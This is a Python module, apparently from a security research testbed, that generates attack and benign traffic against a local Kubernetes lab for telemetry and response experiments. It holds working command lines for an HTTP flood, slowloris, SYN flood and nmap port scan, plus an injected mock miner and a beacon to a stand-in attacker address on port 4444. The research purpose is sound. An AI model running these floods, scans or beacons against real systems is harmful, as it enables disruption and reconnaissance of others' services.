"""Attack and benign-load generators used by the telemetry collection and the response experiments."""
import json, os, signal, subprocess, sys, pathlib, time
ROOT = pathlib.Path(__file__).resolve().parents[1]; TOOLS = str(ROOT / 'tools'); NODEIP = {'node-a': '172.17.0.2', 'node-b': '172.17.0.3', 'node-c': '172.17.0.4'}; P = '30080'
sys.path[:0] = [str(ROOT / 'deploy'), TOOLS]
import cluster as C
def sh(*a, ns=False): return subprocess.Popen((['ip', 'netns', 'exec', 'atk'] if ns else []) + list(a), stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True, cwd=TOOLS)
def stop(p):
    try: os.killpg(p.pid, signal.SIGTERM)
    except Exception: pass
def active():
    return [x for x in C.pods().values() if x['active'] == 'true' and not x['deleting']][0]
MINER = "import time,hashlib\nt=time.time();h=b''\nwhile time.time()-t<{d}:\n  h=hashlib.sha256(h).digest()\n  if {duty}<1 and int(time.time()*10)%10>={duty}*10: time.sleep(0.05)"
BEACON = "import socket,time\nt=time.time()\nwhile time.time()-t<{d}:\n  try: socket.create_connection(('203.0.113.10',4444),0.2)\n  except Exception: pass\n  time.sleep({gap})"
INT = {'httpflood': {'low': 30, 'high': 60}, 'slowloris': {'low': 150, 'high': 300}, 'portscan': {'low': 1500, 'high': 3000},
       'synflood': {'low': 800, 'high': 2500}, 'miner': {'low': 0.5, 'high': 1.0}, 'beacon': {'low': 1, 'high': 5}}
def launch(family, level, d, seed=0):
    a = active(); v = NODEIP[a['node']]; x = INT[family][level]
    if family == 'httpflood': return [sh('ab', '-q', '-k', '-c', str(x), '-t', str(d), '-n', '100000000', '-s', '3', f'http://{v}:{P}/search?q=flood', ns=True)]
    if family == 'slowloris': return [sh('python3', 'slowloris.py', v, P, str(x), str(d), ns=True)]
    if family == 'portscan': return [sh('sh', '-c', f'end=$(($(date +%s)+{int(d)})); while [ $(date +%s) -lt $end ]; do nmap -sS -Pn -n -p- --min-rate {x} --max-retries 0 -T4 {a["ip"]} >/dev/null 2>&1; done', ns=True)]
    if family == 'synflood': return [sh('./synf', v, P, str(x), str(d), '10', '64', '0', '0', '0', str(seed))]
    if family == 'miner': return [sh('k3s', 'kubectl', '-n', C.NS, 'exec', a['name'], '--', 'python3', '-c', MINER.format(d=d, duty=x))]
    if family == 'beacon':
        return [sh('k3s', 'kubectl', '-n', C.NS, 'exec', a['name'], '--', 'python3', '-c', BEACON.format(d=d, gap=round(1 / x, 3)))]
def benign_rate(kind):
    """rate function of the benign client: steady load, a flash crowd, or a search-heavy batch"""
    if kind == 'flash': return lambda t: 70 if 25 <= t < 50 else 20
    return lambda t: 20
def benign_mix(kind): return dict(item=0.3, order=0.2, search=0.5) if kind == 'search' else dict(item=0.6, order=0.4)
def flush():
    for n in NODEIP: subprocess.run(['nsenter', '-t', subprocess.run(['docker', 'inspect', '-f', '{{.State.Pid}}', n], capture_output=True, text=True).stdout.strip(), '-n', 'conntrack', '-F'], capture_output=True)
